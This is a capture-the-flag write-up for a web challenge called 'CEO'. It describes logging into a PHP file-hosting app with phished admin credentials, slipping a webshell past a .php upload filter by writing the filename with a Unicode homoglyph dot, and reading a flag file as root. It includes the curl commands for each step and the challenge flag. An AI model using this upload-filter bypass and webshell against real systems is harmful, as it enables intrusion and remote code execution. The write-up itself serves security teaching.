# CEO

## Category
Web / Phishing

## Summary
"CEO" is the FinalRound remix of the BEAM phishing challenge: a PHP file-transfer
app (BEAM) running on FrankenPHP/Caddy. The intended path is a cold-contact
phishing narrative — an intern sends the CEO a "report link" and steals his
credentials. Once authenticated (the CEO's credentials are `admin`), the app's
naive `.php` upload filter can be bypassed with a single Unicode homoglyph
(U+FE52 SMALL FULL STOP in place of the ASCII `.`), planting a webshell that
FrankenPHP executes as **root**. Reading `/app/flag.txt` returns the flag.

## Steps

1. **Get the target** via the challenge API:
   `curl https://challenges.cncc-2026.xyz/34 -H "Authorization: TOKEN"`
   → `http://13.250.10.247:8204` (BEAM file hosting app).

2. **Authenticate** with the phished CEO credentials `admin:BeamShare2026!`.
   A successful login returns `302 Found` with a fresh `PHPSESSID` (failure
   returns `200` + "Invalid credentials").

3. **Bypass the upload filename filter.** The app rejects filenames ending in
   `.php`, but only checks the literal ASCII bytes. Rename the webshell to
   `zz_probe﹒php` using U+FE52 (SMALL FULL STOP) instead of `.`. The app's
   `endswith(".php")` check fails, but FrankenPHP/Caddy still executes the file
   as PHP when requested from `/uploads/`.

4. **Trigger RCE** as root (`uid=0(root)` — the PHP process runs unprivileged
   config in a container) and read the flag from `/app/flag.txt`.

## Reproduce

```bash
python3 FinalRound/Web/Chall/CEO/solve.py http://13.250.10.247:8204
```

Manual equivalent:

```bash
# login
curl -s -i -X POST http://13.250.10.247:8204/login.php \
  -d "username=admin&password=BeamShare2026!" -c /tmp/cj

# upload webshell (note U+FE52 in filename, not ASCII '.')
curl -s -b /tmp/cj -F "visibility=public" \
  -F 'file=@payload.php;filename=zz_probe﹒php' \
  http://13.250.10.247:8204/

# read flag
curl -s "http://13.250.10.247:8204/uploads/zz_probe%EF%B9%92php?c=cat+/app/flag.txt"
```

## Flag

```
MPTC{cold_contact_beat_the_filter_target_clicked_1c4ce3}
```
